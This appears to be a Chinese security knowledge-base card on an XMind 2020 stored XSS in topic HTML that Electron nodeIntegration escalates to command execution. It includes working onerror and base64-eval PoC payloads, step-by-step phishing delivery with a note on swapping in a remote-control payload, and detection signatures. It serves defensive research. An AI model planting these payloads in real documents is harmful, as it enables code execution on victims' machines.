---
id: web-generic-xss-xmind2020-topic-audio-onerror-electron-rce
title: Xmind 2020 主题 HTML XSS 经大纲视图触发 Electron nodeIntegration 命令执行
type: scenario
domain: web
path: web/generic/xss
technique: xmind-topic-html-xss-electron-node-rce
tags:
- xss
- electron
- nodeintegration
- xmind
- desktop
- rce
- phishing
- audio-onerror
cve: []
severity: high
confidence: high
status: verified
affected_versions: XMind 2020 202101070032（原文复现版本，称当时最新版；未给修复版本）
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V912
  verified_at: '2026-11-17T16:33:58+08:00'
  notes: 11 张图全部读取：图01 明确显示版本 XMind 2020 202101070032（试用模式）、图02 显示'你的 XMind 是最新版'（检查日 2021/5/10），与 affected_versions 标注一致；图03-05 主题注入 audio onerror 并弹 confirm；图06-08 base64 载荷在大纲视图触发 calc；图09 Base64 解码结果与卡片 PoC 完全一致；图10 XMind.exe 命令行 --type=renderer + --app-path=...resources\app.asar 证实 Electron 渲染进程，require('child_process') 成功可证 nodeIntegration 开启；图11 为无关表情图，未采用。与 Notable/CVE-2020-16608 卡（Markdown 预览载体）产品/触发视图/文件载体不同，dedup 工具判 new，非同一链。版本按截图原文明确值保留并注明系原文复现版本、无修复版本；未实测复现。dup-scan 无涉及本篇 pair。
url: /docs/web/generic/xss/web-generic-xss-xmind2020-topic-audio-onerror-electron-rce/
draft: false
kb_aliases:
- Xmind XSS
- Xmind 2020 命令执行
- 思维导图钓鱼
- audio onerror RCE
- 恶意 .xmind 文件
---

## 一句话结论

Xmind 2020 的思维导图主题内容支持 HTML，在"大纲"视图渲染主题时未做过滤，主题中写入 `<audio src=x onerror=...>` 即可执行脚本；而 Xmind 基于 Electron 且渲染进程开启 nodeIntegration，页面脚本可直接 `require('child_process')`，一个恶意 `.xmind` 文件在被打开并切到大纲视图时即可从 XSS 升级为系统命令执行，可替换载荷做远控上线，典型的文件投递型钓鱼链。

## 原理

- **主题 HTML 注入**：Xmind 主题（topic）内容按富文本/HTML 解析，写入 `<audio src=x onerror=confirm("casrc")>` 后，在大纲视图把主题内容渲染成 HTML 时触发 `onerror`，说明渲染环节未对 HTML 标签做编码/过滤，形成存储型 XSS（存储在 .xmind 文档内，随文件分发）。
- **Electron + nodeIntegration**：Xmind 2020 为 Electron 应用（进程命令行可见 `--type=renderer ... --app-path=...\resources\app.asar`），渲染进程启用 nodeIntegration 且无上下文隔离，XSS 获得的 JS 执行上下文同时具备 Node 能力，`require('child_process')` 可直接加载并执行命令，XSS 无需额外逃逸即升级为 RCE。
- **载荷编码技巧**：`onerror` 属性内直接写含引号/反引号的 Node 代码容易被 HTML 属性截断，文中把 JS 代码 Base64 编码后用 `eval(new Buffer(<b64>, 'base64').toString())` 执行，属性中只出现安全字符，便于放入主题内容。
- **传播模型**：恶意内容随 `.xmind` 文件扩散（邮件/IM 附件、资源站分享），受害者双击打开并切换到大纲视图即触发，属于"打开文件即中招"的钓鱼路径；文中称替换命令载荷即可实现 CS 上线等后续控制。

## 触发条件

- 受影响的 Xmind 2020 桌面版（原文复现版本 202101070032，称当时最新版；原文未给出修复版本）。
- 受害者打开攻击者构造的 `.xmind` 文件，并被诱导切换到大纲视图（主题内容在该视图被渲染为 HTML）。
- 应用为 Electron 且渲染进程开启 nodeIntegration（该版本默认如此，从进程命令行与 payload 直接 require 成功可证）。

## 利用步骤

1. 新建思维导图，在主题内容中插入 `<audio src=x onerror=confirm("casrc")>`，切换大纲视图验证 XSS 弹窗。
2. 将命令执行 JS 做 Base64 编码：`require('child_process').exec('calc.exe',(error, stdout, stderr)=>{alert(`stdout: ${stdout}`);});`。
3. 主题内容替换为 RCE 载荷：`<audio src=http://a onerror='eval(new Buffer(`<base64>`,`base64`).toString())'>`。
4. 保存为 `.xmind` 文件并投递给受害者（附件/分享链接），受害者打开并切换大纲视图后命令执行。
5. 替换 exec 的命令为远控/CS 载荷即可上线。

## PoC

```html
<audio src=x onerror=confirm("casrc")>
```

```html
<audio src=http://a onerror='eval(new Buffer(`cmVxdWlyZSgnY2hpbGRfcHJvY2VzcycpLmV4ZWMoJ2NhbGMuZXhlJywoZXJyb3IsIHN0ZG91dCwgc3RkZXJyKT0+e2FsZXJ0KGBzdGRvdXQ6ICR7c3Rkb3V0fWApO30pOw==`,`base64`).toString())'>
```

```text
# Base64 解码后的执行体：
# require('child_process').exec('calc.exe',(error, stdout, stderr)=>{alert(`stdout: ${stdout}`);});
# 实测效果：打开恶意文档并在大纲视图渲染后弹出计算器（calc.exe 被拉起）。
```

## 变体与关联

- 与 [[web-generic-xss-electron-nodeintegration-renderer-rce]]（Notable / CVE-2020-16608）同属 Electron nodeIntegration 开启时"渲染 XSS 直接升级 RCE"的类别：该卡是恶意 Markdown 渲染场景，本卡是思维导图主题 HTML 渲染场景，产品、触发视图与载荷载体（.xmind 文件）不同。
- 与 [[web-generic-xss-antsword-webshell-response-electron-rce]]、[[desktop-client-xss-showsavefilepicker-bat-rce]] 等桌面客户端 XSS 卡同属客户端 XSS 利用家族，但本卡无需二次社工交互（打开文件并切视图即执行）。
- 与常规 Web 反射型 XSS 钓鱼卡的区别：攻击载体是文档文件而非 URL，绕过邮件网关对 URL 的检测，可信度来自"同事发来的思维导图"场景。

## 检测与防御

- 关注 Xmind 官方修复更新并升级（原文未给修复版本）；Electron 层面应关闭 nodeIntegration、开启 contextIsolation 与 sandbox，对主题/大纲渲染的 HTML 内容使用白名单 sanitizer。
- 邮件/IM 网关检测 `.xmind` 等文档内的 `<audio`、`onerror`、`eval(`、`Buffer(`、Base64 长串等 XSS/命令执行特征。
- EDR 监控 Xmind 进程派生子进程（cmd、powershell、calc、mshta 等）的异常行为。
- 用户不打开来源不明的思维导图/办公文档附件；企业内对共享文档做来源校验。
